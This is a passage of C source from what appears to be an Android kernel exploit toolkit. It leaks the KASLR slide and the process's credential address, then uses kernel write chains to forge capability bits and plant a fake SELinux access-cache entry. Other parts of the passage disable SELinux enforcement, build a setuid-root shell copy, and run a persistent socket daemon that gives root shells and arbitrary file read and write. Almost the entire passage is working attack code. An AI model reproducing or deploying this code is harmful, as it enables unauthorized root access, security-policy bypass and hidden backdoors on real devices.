      for (size_t i = 0; i < sizeof(want)/sizeof(want[0]); i++)
        if (P & (1ULL << want[i])) score++;
      if ((P & (1ULL << 0)) && (P & (1ULL << 21))) score += 100; /* CHOWN + SYS_ADMIN required */
      if (P & (1ULL << 0)) score += 15;    /* CAP_CHOWN */
      if (P & (1ULL << 1)) score += 5;     /* CAP_DAC_OVERRIDE */
      if (P & (1ULL << 3)) score += 8;     /* CAP_FOWNER */
      if (P & (1ULL << 7)) score += 10;    /* CAP_SETUID */
      if (P & (1ULL << 21)) score += 10;   /* CAP_SYS_ADMIN */
      if (P & (1ULL << 34)) score += 40;   /* CAP_SYSLOG: dmesg */
      if (P & (1ULL << 33)) score += 15;   /* CAP_MAC_ADMIN */
      if (P & (1ULL << 31)) score += 15;   /* CAP_SETFCAP */
      if (score > bestscore) { bestscore = score; best = P; *out_page = bases[bi]; }
    }
  }
  return best;
}

int capget2_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("capget2: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("capget2: SLIDE=%016zx\n", sl);
  uintptr_t cred = y75_perf_cred_leak();
  if (!cred) { pr_error("capget2: cred leak failed\n"); return 1; }
  pr_success("capget2: cred=%016zx\n", cred);
  uintptr_t bases[4];
  for (int i = 0; i < 4; i++) {
    bases[i] = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!bases[i]) { pr_error("capget2: prepare %d failed\n", i); return 1; }
  }
  uintptr_t page = 0;
  uintptr_t capv = pick_cap_value_full(bases, 4, &page);
  pr_success("capget2: P=%016zx page=%016zx\n", capv, page);
  int rc = chain_write_delay(page, cred + 0x38, capv, 0, 50000);
  pr_info("capget2: cap_effective code=%d\n", rc);
  struct cap_hdr hdr = { 0x20080522u, 0 };
  struct cap_data cd[2] = { {0,0,0}, {0,0,0} };
  long cr = syscall(SYS_capget, &hdr, cd);
  pr_info("capget2: capget ret=%ld eff=%08x%08x\n", cr, cd[1].effective, cd[0].effective);
  {
    char *buf = malloc(1 << 20);
    if (buf) {
      errno = 0;
      long n = syscall(SYS_syslog, 3 /* READ_ALL */, buf, (1 << 20) - 1);
      pr_info("capget2: syslog ret=%ld errno=%d\n", n, errno);
      if (n > 0) {
        buf[n] = 0;
        int fd = open("/data/local/tmp/dmesg_cap.txt",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd >= 0) { ssize_t w = write(fd, buf, (size_t)n); (void)w; close(fd); }
      }
      free(buf);
    }
  }
  return 0;
}

/* Marker fd held across setuid: write() needs no permission re-check. */
static int cap_mfd = -1;
static void cap_mark(const char *fmt, ...) {
  if (cap_mfd < 0) return;
  char b[160];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(b, sizeof b, fmt, ap);
  va_end(ap);
  if (n > 0) { ssize_t w = write(cap_mfd, b, (size_t)n); (void)w; }
}

/* Recycle the AVC so stale cached denials (flags 0, from before
 * permissive_map was live) can be reclaimed. Read-only: opens /proc files. */
static void avc_churn(int rounds) {
  for (int round = 0; round < rounds; round++) {
    DIR *pd = opendir("/proc");
    if (!pd) break;
    struct dirent *de;
    while ((de = readdir(pd))) {
      int pid = atoi(de->d_name);
      if (pid <= 1) continue;
      static const char *subs[] = { "status", "attr/current", "stat", "cmdline" };
      for (size_t k = 0; k < sizeof(subs)/sizeof(subs[0]); k++) {
        char path[64];
        snprintf(path, sizeof(path), "/proc/%d/%s", pid, subs[k]);
        int f = open(path, O_RDONLY); if (f >= 0) close(f);
      }
    }
    closedir(pd);
  }
}

/* One cap-injection chain, then mount a tmpfs in the same process. The
 * SELinux mount check is permissive while permissive_map is live; the
 * capability check still needs CAP_SYS_ADMIN (bit 21) in cap_effective,
 * which is picked from the prepared page bases. */
int capmount_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("capmount: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("capmount: SLIDE=%016zx\n", sl);
  cap_mfd = open("/data/local/tmp/credstate.txt", O_WRONLY | O_APPEND);
  cap_mark("capmount: start slide=%zx\n", (size_t)sl);
  uintptr_t cred = y75_perf_cred_leak();
  if (!cred) { pr_error("capmount: cred leak failed\n"); return 1; }
  pr_success("capmount: cred=%016zx\n", cred);
  uintptr_t bases[3];
  for (int i = 0; i < 3; i++) {
    bases[i] = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!bases[i]) { pr_error("capmount: prepare %d failed\n", i); return 1; }
  }
  uintptr_t page = 0;
  uintptr_t capv = pick_cap_value_full(bases, 3, &page);
  pr_success("capmount: P=%016zx page=%016zx sys_admin_bit=%d\n",
             capv, page, (int)((capv >> 21) & 1));
  int rc = chain_write_delay(page, cred + 0x38, capv, 0, 50000);
  pr_info("capmount: cap_effective code=%d\n", rc);
  struct cap_hdr hdr = { 0x20080522u, 0 };
  struct cap_data cd[2] = { {0,0,0}, {0,0,0} };
  long cr = syscall(SYS_capget, &hdr, cd);
  pr_info("capmount: capget ret=%ld eff=%08x%08x\n", cr, cd[1].effective, cd[0].effective);
  avc_churn(4);
  const char *mpath = "/data/local/tmp/mnt";
  mkdir("/data/local/tmp/mnt", 0755);
  errno = 0;
  int mr = mount("tmpfs", "/data/local/tmp/mnt", "tmpfs", 0, "mode=0755");
  pr_info("capmount: mount ret=%d errno=%d\n", mr, errno);
  cap_mark("capmount: mount1=%d errno=%d\n", mr, errno);
  if (mr != 0) {
    /* different target type: fresh (ssid, tsid, tclass) */
    errno = 0;
    int dr = mkdir("/dev/y75mnt", 0755);
    pr_info("capmount: mkdir /dev/y75mnt ret=%d errno=%d\n", dr, errno);
    errno = 0;
    mr = mount("tmpfs", "/dev/y75mnt", "tmpfs", 0, "mode=0755");
    pr_info("capmount: mount2 ret=%d errno=%d\n", mr, errno);
    cap_mark("capmount: mount2=%d errno=%d\n", mr, errno);
    if (mr == 0) mpath = "/dev/y75mnt";
  }
  if (mr != 0) {
    pr_success("capmount: lingering after failed mount\n");
    cap_mark("capmount: linger-nomount\n");
    for (;;) sleep(300);
    return 0;
  }
  pr_success("capmount: tmpfs mounted\n");
  setvbuf(stdout, NULL, _IONBF, 0);
  cap_mark("capmount: mounted\n");
  /* No setuid: CAP_CHOWN/CAP_FOWNER/DAC_OVERRIDE come from the injected
   * pointer bits, so the artifact can be created while still uid 2000. */
  {
    cap_mark("capmount: pre-open-sh\n");
    int in = open("/system/bin/sh", O_RDONLY);
    cap_mark("capmount: open-sh in=%d errno=%d\n", in, errno);
    char rpath[64];
    snprintf(rpath, sizeof rpath, "%s/xsh", mpath);
    int out = open(rpath, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    cap_mark("capmount: open-rsh out=%d errno=%d\n", out, errno);
    if (in >= 0 && out >= 0) {
      char b[65536];
      ssize_t n;
      while ((n = read(in, b, sizeof b)) > 0) {
        ssize_t w = write(out, b, (size_t)n);
        if (w != n) break;
      }
      close(in);
      close(out);
      errno = 0;
      int cr = chown(rpath, 0, 0);
      cap_mark("capmount: chown=%d errno=%d\n", cr, errno);
      errno = 0;
      int cm = chmod(rpath, 04755);
      cap_mark("capmount: chmod=%d errno=%d\n", cm, errno);
      pr_success("capmount: %s setuid-ready\n", rpath);
    } else {
      pr_info("capmount: copy sh failed in=%d out=%d errno=%d\n", in, out, errno);
      cap_mark("capmount: copy-failed\n");
    }
    cap_mark("capmount: pre-enforce\n");
    int efd = open("/sys/fs/selinux/enforce", O_WRONLY);
    cap_mark("capmount: open-enforce fd=%d errno=%d\n", efd, errno);
    if (efd >= 0) {
      ssize_t w = write(efd, "0", 1);
      close(efd);
      pr_info("capmount: enforce write=%zd\n", w);
      cap_mark("capmount: enforce-done w=%zd\n", w);
    } else {
      pr_info("capmount: enforce open errno=%d\n", errno);
    }
    pr_success("capmount: lingering with caps; reboot to reset\n");
    cap_mark("capmount: linger\n");
    for (;;) sleep(300);
  }
  return 0;
}

/* Pick a payload address P that contains all bits in req, maximizing the
 * number of low 32-bit cap bits. */
static uintptr_t pick_cap_req(uintptr_t *bases, int n, uint64_t req,
                              uintptr_t *out_page) {
  uintptr_t best = 0;
  int bestscore = -1;
  for (int bi = 0; bi < n; bi++) {
    uintptr_t pb = bases[bi] + SKB_DATA_DELTA;
    for (size_t off = 0x800; off < 0x8000; off++) {
      if (off >= 0x1350 && off < 0x1390) continue;   /* fake lock */
      if (off >= 0x2220 && off < 0x22A0) continue;   /* fake waiter */
      if (off >= 0x3200 && off < 0x3DB0) continue;   /* fake task */
      if (off >= 0x5EC0 && off < 0x6EC0) continue;   /* fake PGD */
      uintptr_t P = pb + off;
      if ((P & req) != req) continue;
      int score = __builtin_popcountll((uint64_t)P & 0xffffffffULL);
      if (score > bestscore) { bestscore = score; best = P; *out_page = bases[bi]; }
    }
  }
  return best;
}

/* Full-caps closure: cap_effective = Pe (SYS_PTRACE|SETUID, so the exec
 * downgrade block is skipped), cap_bset = Pb (SYS_ADMIN), then exec a shell.
 * The 4.14 exec root rule hands the new shell the bounding set, so the shell
 * keeps CAP_SYS_ADMIN. Run from a plain adb shell (uid 2000): all prepares
 * happen first, then the credzero euid write in-process (prepare dies as euid
 * 0), then setresuid and the two cap writes. */
int capbset_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("capbset: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  setvbuf(stdout, NULL, _IONBF, 0);
  /* marker fd: as uid 0 we can only append to a root-owned file */
  cap_mfd = open("/data/local/tmp/root_proof", O_WRONLY | O_APPEND);
  cap_mark("capbset: start slide=%zx uid=%d euid=%d\n", (size_t)sl,
           (int)getuid(), (int)geteuid());
  pr_success("capbset: SLIDE=%016zx uid=%d euid=%d\n", sl, (int)getuid(), (int)geteuid());
  uintptr_t cred = 0;
  for (int t = 0; t < 3 && !cred; t++) {
    cred = y75_perf_cred_leak();
    cap_mark("capbset: cred-try%d=%zx\n", t, (size_t)cred);
  }
  if (!cred) { pr_error("capbset: cred leak failed\n"); return 1; }
  cap_mark("capbset: cred=%zx\n", (size_t)cred);
  pr_success("capbset: cred=%016zx\n", cred);
  /* All prepares must happen while euid != 0 (prepare dies as euid 0). */
  uintptr_t pages[7];
  for (int i = 0; i < 7; i++) {
    pages[i] = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    cap_mark("capbset: prep%d=%zx\n", i, (size_t)pages[i]);
    if (!pages[i]) { pr_error("capbset: prepare %d failed\n", i); return 1; }
  }
  /* Step 1: euid = 0 with the zero-write shape, then setresuid(0,0,0). */
  int eok = 0;
  for (int a = 0; a < 2 && !eok; a++) {
    /* one chain per fresh worker: a second chain in the same process did not
     * land in measured runs */
    pid_t w = fork();
    if (w == 0) { chain_zero_write_delay(pages[a], cred + 0x10, 50000); _exit(0); }
    if (w > 0) { int st; waitpid(w, &st, 0); }
    eok = (geteuid() == 0);
    cap_mark("capbset: euid try=%d euid=%d\n", a, (int)geteuid());
    pr_info("capbset: euid try=%d euid=%d\n", a, (int)geteuid());
  }
  if (!eok) { pr_error("capbset: euid write failed\n"); return 1; }
  if (setresuid(0, 0, 0) != 0)
    pr_warning("capbset: setresuid errno=%d uid=%d euid=%d\n",
               errno, (int)getuid(), (int)geteuid());
  cap_mark("capbset: post-setresuid uid=%d euid=%d\n", (int)getuid(), (int)geteuid());
  pr_info("capbset: post-setresuid uid=%d euid=%d\n", (int)getuid(), (int)geteuid());
  /* setresuid installed a NEW cred object: re-leak and retarget. */
  {
    uintptr_t nc = 0;
    for (int t = 0; t < 3 && !nc; t++) nc = y75_perf_cred_leak();
    cap_mark("capbset: cred-after-setresuid=%zx\n", (size_t)nc);
    pr_info("capbset: cred-after-setresuid=%016zx\n", nc);
    if (!nc) { pr_error("capbset: cred re-leak failed\n"); return 1; }
    cred = nc;
  }
  /* Step 2: cap_effective (SYS_PTRACE|SETUID) then cap_bset (SYS_ADMIN). */
  uintptr_t pg1 = 0, pg2 = 0;
  uintptr_t Pe = pick_cap_req(&pages[2], 5, (1ULL << 19) | (1ULL << 7), &pg1);
  uintptr_t rest[4];
  int rn = 0;
  for (int i = 2; i < 7; i++) if (pages[i] != pg1) rest[rn++] = pages[i];
  uintptr_t Pb = pick_cap_req(rest, rn, (1ULL << 21), &pg2);
  if (!Pe || !Pb) { pr_error("capbset: no suitable P\n"); return 1; }
  cap_mark("capbset: Pe=%zx Pb=%zx\n", (size_t)Pe, (size_t)Pb);
  pr_success("capbset: Pe=%016zx Pb=%016zx\n", Pe, Pb);
  pid_t w1 = fork();
  if (w1 == 0) { chain_write_delay(pg1, cred + 0x38, Pe, 0, 50000); _exit(0); }
  if (w1 > 0) { int st; waitpid(w1, &st, 0); }
  cap_mark("capbset: eff-worker done\n");
  pr_info("capbset: cap_effective worker done\n");
  pid_t w2 = fork();
  if (w2 == 0) { chain_write_delay(pg2, cred + 0x40, Pb, 0, 50000); _exit(0); }
  if (w2 > 0) { int st; waitpid(w2, &st, 0); }
  cap_mark("capbset: bset-worker done\n");
  pr_info("capbset: cap_bset worker done\n");
  struct cap_hdr hdr = { 0x20080522u, 0 };
  struct cap_data cd[2] = { {0,0,0}, {0,0,0} };
  long cr = syscall(SYS_capget, &hdr, cd);
  cap_mark("capbset: capget=%ld eff=%08x%08x prm=%08x%08x\n", cr,
           cd[1].effective, cd[0].effective, cd[1].permitted, cd[0].permitted);
  pr_info("capbset: capget ret=%ld eff=%08x%08x prm=%08x%08x\n", cr,
          cd[1].effective, cd[0].effective, cd[1].permitted, cd[0].permitted);
  cap_mark("capbset: pre-status-open\n");
  {
    char sb[256];
    int fd = open("/proc/self/status", O_RDONLY);
    cap_mark("capbset: status-fd=%d errno=%d\n", fd, errno);
    ssize_t n = fd >= 0 ? read(fd, sb, sizeof(sb) - 1) : -1;
    if (fd >= 0) close(fd);
    if (n > 0) {
      sb[n] = 0;
      char *l = strstr(sb, "CapBnd:");
      if (l) { char *e = strchr(l, '\n'); if (e) *e = 0; pr_info("capbset: %s\n", l); }
    }
  }
  cap_mark("capbset: pre-exec\n");
  pr_success("capbset: exec shell\n");
  char *argv[] = { "/system/bin/sh", "-i", NULL };
  extern char **environ;
  execve("/system/bin/sh", argv, environ);
  pr_warning("capbset: exec failed errno=%d; lingering\n", errno);
  for (;;) sleep(300);
  return 0;
}

/* Minimal cap-holding daemon: one chain gives CAP_SYS_ADMIN|CAP_DAC_OVERRIDE,
 * then serve requests on /data/local/tmp/capd.sock. Must be launched from the
 * adb shell (uid 2000): prepare dies when run as euid 0 (measured). The chain
 * process forks; the child setsid()s so the adb session teardown cannot kill
 * it, and keeps the caps in-process. */
int capd_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("capd: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("capd: SLIDE=%016zx\n", sl);
  uintptr_t cred = 0;
  for (int t = 0; t < 3 && !cred; t++) cred = y75_perf_cred_leak();
  if (!cred) { pr_error("capd: cred leak failed\n"); return 1; }
  pr_success("capd: cred=%016zx\n", cred);
  uintptr_t bases[3];
  for (int i = 0; i < 3; i++) {
    bases[i] = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!bases[i]) { pr_error("capd: prepare %d failed\n", i); return 1; }
  }
  uintptr_t page = 0;
  uintptr_t P = pick_cap_req(bases, 3, (1ULL << 21), &page);
  if (!P) { pr_error("capd: no suitable P\n"); return 1; }
  pr_success("capd: P=%016zx\n", P);
  int rc = chain_write_delay(page, cred + 0x38, P, 0, 50000);
  pr_info("capd: cap_effective code=%d\n", rc);
  struct cap_hdr hdr = { 0x20080522u, 0 };
  struct cap_data cd[2] = { {0,0,0}, {0,0,0} };
  long cr = syscall(SYS_capget, &hdr, cd);
  pr_info("capd: capget ret=%ld eff=%08x%08x\n", cr, cd[1].effective, cd[0].effective);
  pid_t dp = fork();
  if (dp != 0) { pr_success("capd: daemon pid=%d\n", (int)dp); return 0; }
  setsid();
  /* detach stdio so the adb shell sees EOF and returns */
  {
    int nul = open("/dev/null", O_RDWR);
    if (nul >= 0) { dup2(nul, 0); dup2(nul, 1); dup2(nul, 2); if (nul > 2) close(nul); }
  }
  const char *sp = "/data/local/tmp/capd.sock";
  unlink(sp);
  int ls = socket(AF_UNIX, SOCK_STREAM, 0);
  if (ls < 0) return 1;
  struct sockaddr_un sa;
  memset(&sa, 0, sizeof sa);
  sa.sun_family = AF_UNIX;
  snprintf(sa.sun_path, sizeof sa.sun_path, "%s", sp);
  if (bind(ls, (struct sockaddr *)&sa, sizeof sa) != 0) return 1;
  listen(ls, 4);
  for (;;) {
    int c = accept(ls, NULL, NULL);
    if (c < 0) { sleep(1); continue; }
    /* peer-uid allowlist: shell/adb (2000) and root only */
    struct ucred uc;
    socklen_t ul = sizeof uc;
    if (getsockopt(c, SOL_SOCKET, SO_PEERCRED, &uc, &ul) != 0 ||
        (uc.uid != 2000 && uc.uid != 0)) {
      dprintf(c, "denied uid=%d\n", getsockopt(c, SOL_SOCKET, SO_PEERCRED, &uc, &ul) == 0 ? (int)uc.uid : -1);
      close(c);
      continue;
    }
    char req[512];
    ssize_t n = read(c, req, sizeof(req) - 1);
    if (n <= 0) { close(c); continue; }
    req[n] = 0;
    char *nl = strchr(req, '\n');
    if (nl) *nl = 0;
    if (strcmp(req, "id") == 0) {
      dprintf(c, "uid=%d euid=%d eff=%08x%08x\n",
              (int)getuid(), (int)geteuid(), cd[1].effective, cd[0].effective);
    } else if (strncmp(req, "read ", 5) == 0) {
      int fd = open(req + 5, O_RDONLY);
      if (fd < 0) dprintf(c, "open errno=%d\n", errno);
      else {
        char b[1024]; ssize_t k;
        while ((k = read(fd, b, sizeof b)) > 0)
          if (write(c, b, (size_t)k) != k) break;
        close(fd);
      }
    } else if (strncmp(req, "write ", 6) == 0) {
      char *path = req + 6;
      char *txt = strchr(path, ' ');
      if (txt) *txt++ = 0;
      if (!txt) txt = path + strlen(path);
      int fd = open(path, O_WRONLY | O_CREAT, 0644);
      int r = -1;
      if (fd >= 0) { r = (int)write(fd, txt, strlen(txt)); close(fd); }
      dprintf(c, "write %s ret=%d errno=%d\n", path, r, errno);
    } else if (strcmp(req, "sh") == 0) {
      /* interactive uid-0 shell with the client socket as stdio */
      pid_t ch = fork();
      if (ch == 0) {
        setsid();
        dup2(c, 0); dup2(c, 1); dup2(c, 2);
        setgid(0); setuid(0);
        execl("/system/bin/sh", "sh", "-i", NULL);
        _exit(127);
      }
      int st = 0;
      if (ch > 0) waitpid(ch, &st, 0);
      dprintf(c, "exit=%d\n", st);
    } else if (strncmp(req, "mount ", 6) == 0) {
      int r = mount("tmpfs", req + 6, "tmpfs", 0, "mode=0777");
      dprintf(c, "mount %s ret=%d errno=%d\n", req + 6, r, errno);
    } else if (strncmp(req, "remount ", 8) == 0) {
      int r = mount(NULL, req + 8, NULL, MS_REMOUNT, NULL);
      dprintf(c, "remount %s ret=%d errno=%d\n", req + 8, r, errno);
    } else if (strncmp(req, "ls ", 3) == 0) {
      DIR *dd = opendir(req + 3);
      if (!dd) dprintf(c, "opendir errno=%d\n", errno);
      else {
        struct dirent *de;
        while ((de = readdir(dd))) dprintf(c, "%s\n", de->d_name);
        closedir(dd);
      }
    } else if (strncmp(req, "open ", 5) == 0) {
      int fd = open(req + 5, O_RDONLY);
      if (fd < 0) dprintf(c, "open errno=%d\n", errno);
      else {
        struct msghdr msg;
        memset(&msg, 0, sizeof msg);
        char tag = 'F';
        struct iovec io = { &tag, 1 };
        char cbuf[CMSG_SPACE(sizeof(int))];
        msg.msg_iov = &io; msg.msg_iovlen = 1;
        msg.msg_control = cbuf; msg.msg_controllen = sizeof cbuf;
        struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
        cm->cmsg_level = SOL_SOCKET;
        cm->cmsg_type = SCM_RIGHTS;
        cm->cmsg_len = CMSG_LEN(sizeof(int));
        memcpy(CMSG_DATA(cm), &fd, sizeof fd);
        ssize_t w = sendmsg(c, &msg, 0); (void)w;
        close(fd);
      }
    } else if (strncmp(req, "shell ", 6) == 0) {
      const char *op = "/data/local/tmp/capd_shell.out";
      pid_t ch = fork();
      if (ch == 0) {
        setsid();
        /* open before setuid: the child still has CAP_DAC_OVERRIDE */
        int of = open(op, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (of >= 0) { dup2(of, 1); dup2(of, 2); if (of > 2) close(of); }
        int nul = open("/dev/null", O_RDONLY);
        if (nul >= 0) { dup2(nul, 0); if (nul > 2) close(nul); }
        setgid(0); setuid(0);
        execl("/system/bin/sh", "sh", "-c", req + 6, NULL);
        _exit(127);
      }
      int ferr = errno;
      int st = 0;
      if (ch > 0) waitpid(ch, &st, 0);
      int rf = open(op, O_RDONLY);
      int sent = 0;
      if (rf >= 0) {
        char b[1024];
        ssize_t k;
        while ((k = read(rf, b, sizeof b)) > 0) {
          sent += (int)k;
          if (write(c, b, (size_t)k) != k) break;
        }
        close(rf);
        unlink(op);
      }
      dprintf(c, "fork=%d ferr=%d st=%d rf=%d sent=%d\n",
              (int)ch, ferr, st, rf, sent);
    } else {
      dprintf(c, "commands: id | read | write | open | ls | mount | remount | shell\n");
    }
    close(c);
  }
  return 0;
}

/* Client for capd: request from stdin, reply to stdout. */
int capc_run(void) {
  int s = socket(AF_UNIX, SOCK_STREAM, 0);
  if (s < 0) { pr_error("capc: socket errno=%d\n", errno); return 1; }
  struct sockaddr_un sa;
  memset(&sa, 0, sizeof sa);
  sa.sun_family = AF_UNIX;
  snprintf(sa.sun_path, sizeof sa.sun_path, "%s", "/data/local/tmp/capd.sock");
  if (connect(s, (struct sockaddr *)&sa, sizeof sa) != 0) {
    pr_error("capc: connect errno=%d\n", errno);
    return 1;
  }
  char b[1024];
  ssize_t n;
  /* one request line, byte by byte, so "sh" leaves the rest of stdin */
  int rl = 0;
  while (rl < (int)sizeof(b) - 1) {
    ssize_t k = read(0, b + rl, 1);
    if (k <= 0) break;
    rl++;
    if (b[rl - 1] == '\n') break;
  }
  b[rl] = 0;
  if (rl > 0) { ssize_t w = write(s, b, (size_t)rl); (void)w; }
  if (rl >= 2 && b[0] == 's' && b[1] == 'h' && (b[2] == '\n' || b[2] == 0)) {
    /* interactive shell relay */
    int in_open = 1;
    for (;;) {
      struct pollfd pf[2];
      pf[0].fd = in_open ? 0 : -1; pf[0].events = POLLIN; pf[0].revents = 0;
      pf[1].fd = s; pf[1].events = POLLIN; pf[1].revents = 0;
      if (poll(pf, 2, -1) <= 0) break;
      if (pf[0].revents) {
        ssize_t k = read(0, b, sizeof b);
        if (k <= 0) in_open = 0;
        else { ssize_t w = write(s, b, (size_t)k); if (w != k) break; }
      }
      if (pf[1].revents) {
        ssize_t k = read(s, b, sizeof b);
        if (k <= 0) break;
        ssize_t w = write(1, b, (size_t)k); (void)w;
      }
    }
  } else {
    shutdown(s, SHUT_WR);
    {
      struct msghdr msg;
      memset(&msg, 0, sizeof msg);
      struct iovec io = { b, sizeof b - 1 };
      char cbuf[CMSG_SPACE(sizeof(int))];
      msg.msg_iov = &io; msg.msg_iovlen = 1;
      msg.msg_control = cbuf; msg.msg_controllen = sizeof cbuf;
      n = recvmsg(s, &msg, 0);
      int rfd = -1;
      for (struct cmsghdr *cm = CMSG_FIRSTHDR(&msg); cm; cm = CMSG_NXTHDR(&msg, cm))
        if (cm->cmsg_level == SOL_SOCKET && cm->cmsg_type == SCM_RIGHTS)
          memcpy(&rfd, CMSG_DATA(cm), sizeof rfd);
      if (rfd >= 0) {
        printf("received fd=%d:\n", rfd);
        char rb[512]; ssize_t k;
        while ((k = read(rfd, rb, sizeof rb)) > 0) {
          ssize_t w = write(1, rb, (size_t)k); (void)w;
        }
        close(rfd);
      } else if (n > 0) {
        b[n] = 0;
        fputs(b, stdout);
      }
    }
    while ((n = read(s, b, sizeof b)) > 0) {
      ssize_t w = write(1, b, (size_t)n); (void)w;
    }
  }
  close(s);
  return 0;
}

/* One-chain per-tuple SELinux grant (no heap leak, no ro_after_init write):
 * 1) cap chain gives CAP_SYS_NICE/ADMIN so the capability LSM hook is reached
 *    (read-only probe measured 0 avc_lookup hits without caps);
 * 2) perf leak reads the (ssid,tsid,tclass) the capability check uses;
 * 3) one reverse-shape chain points avc_cache.slots[hash] at a fake avc_node
 *    in our payload page with avd.allowed = ~0.
 * Verify: sched_setscheduler(SCHED_FIFO) must stop returning EPERM. */
int avc1_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("avc1: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("avc1: SLIDE=%016zx\n", sl);
  uintptr_t cred = y75_perf_cred_leak();
  if (!cred) { pr_error("avc1: cred leak failed\n"); return 1; }
  pr_success("avc1: cred=%016zx\n", cred);

  uintptr_t cap_page = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  if (!cap_page) { pr_error("avc1: cap page failed\n"); return 1; }
  uintptr_t capv = pick_cap_value(cap_page);
  int r1 = chain_write_delay(cap_page, cred + 0x38, capv, 0, 50000);
  pr_info("avc1: cap_effective code=%d P=%016zx\n", r1, capv);
  struct cap_hdr hdr = { 0x20080522u, 0 };
  struct cap_data cd[2] = { {0,0,0}, {0,0,0} };
  long cr = syscall(SYS_capget, &hdr, cd);
  pr_info("avc1: capget ret=%ld eff=%08x%08x\n", cr, cd[1].effective, cd[0].effective);

  uint32_t ssid = 0, tsid = 0, tclass = 0;
  int votes = 0;
  if (y75_perf_avc_leak(&ssid, &tsid, &tclass, &votes) != 0 || votes < 1) {
    pr_error("avc1: tuple leak failed ssid=%u tsid=%u tclass=%u votes=%d\n",
             ssid, tsid, tclass, votes);
    return 1;
  }
  pr_success("avc1: tuple ssid=%u tsid=%u tclass=%u votes=%d\n",
             ssid, tsid, tclass, votes);

  avc_fake_ssid = ssid;
  avc_fake_tsid = tsid;
  avc_fake_tclass = tclass;
  uintptr_t pb = prepare_controlled_page(PAGE_PAYLOAD_AVC);
  if (!pb) { pr_error("avc1: avc page failed\n"); return 1; }
  uintptr_t node = pb + SKB_DATA_DELTA + AVC_NODE_OFF;
  uint32_t bucket = (ssid ^ (tsid << 2) ^ (tclass << 4)) & 0x1ffu;
  uintptr_t slot = text_addr(KIMAGE_TEXT_BASE + AVC_CACHE_THRESHOLD_OFF + 8 +
                             (uintptr_t)bucket * 8);
  pr_info("avc1: node=%016zx list=%016zx slot=%016zx bucket=%u\n",
          node, node + AVC_NODE_LIST_OFF, slot, bucket);
  int r2 = chain_write_delay(pb, slot, node + AVC_NODE_LIST_OFF, 1, 50000);
  pr_info("avc1: slot insert code=%d\n", r2);

  /* The denied capability check is the CAPABILITY-class tuple we just faked
   * allowed. Verify with a syscall whose cap bit is present in capv:
   * chroot(18) is process-local and harmless; sethostname(21) with a bad
   * pointer must go EPERM -> EFAULT; sched_setscheduler(23) only when NICE. */
  struct sched_param sp;
  memset(&sp, 0, sizeof sp);
  sp.sched_priority = 99;
  uint32_t cl = (uint32_t)capv;
  pr_info("avc1: cap low=%08x sys_admin=%d sys_nice=%d chroot=%d setuid=%d\n",
          cl, (cl >> 21) & 1, (cl >> 23) & 1, (cl >> 18) & 1, (cl >> 7) & 1);
  if ((cl >> 18) & 1) {
    errno = 0;
    int cr2 = chroot("/");
    pr_info("avc1: chroot(/) ret=%d errno=%d (0=allowed)\n", cr2, errno);
  }
  errno = 0;
  int sr = sched_setscheduler(0, SCHED_FIFO, &sp);
  pr_info("avc1: sched_setscheduler FIFO ret=%d errno=%d\n", sr, errno);
  errno = 0;
  long sh = syscall(SYS_sethostname, (char *)1, 1);
  pr_info("avc1: sethostname(bad ptr) ret=%ld errno=%d (14=EFAULT means allowed)\n",
          sh, errno);
  return 0;
}

int caprt_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("caprt: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("caprt: SLIDE=%016zx\n", sl);
  uintptr_t cred = y75_perf_cred_leak();
  if (!cred) { pr_error("caprt: cred leak failed\n"); return 1; }
  pr_success("caprt: cred=%016zx\n", cred);
  uintptr_t pages[3];
  for (int i = 0; i < 3; i++) {
    pages[i] = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!pages[i]) { pr_error("caprt: prepare %d failed\n", i); return 1; }
  }
  uintptr_t capv = pick_cap_value(pages[0]);
  int r1 = chain_write_delay(pages[0], cred + 0x38, capv, 0, 50000);
  pr_info("caprt: cap_effective code=%d P=%016zx\n", r1, capv);
  int r2 = chain_write_delay(pages[1], cred + 0x40, capv, 0, 50000);
  pr_info("caprt: cap_bset code=%d\n", r2);
  int r3 = chain_write_delay(pages[2], cred + 0x30, capv, 0, 50000);
  pr_info("caprt: cap_permitted code=%d\n", r3);
  errno = 0;
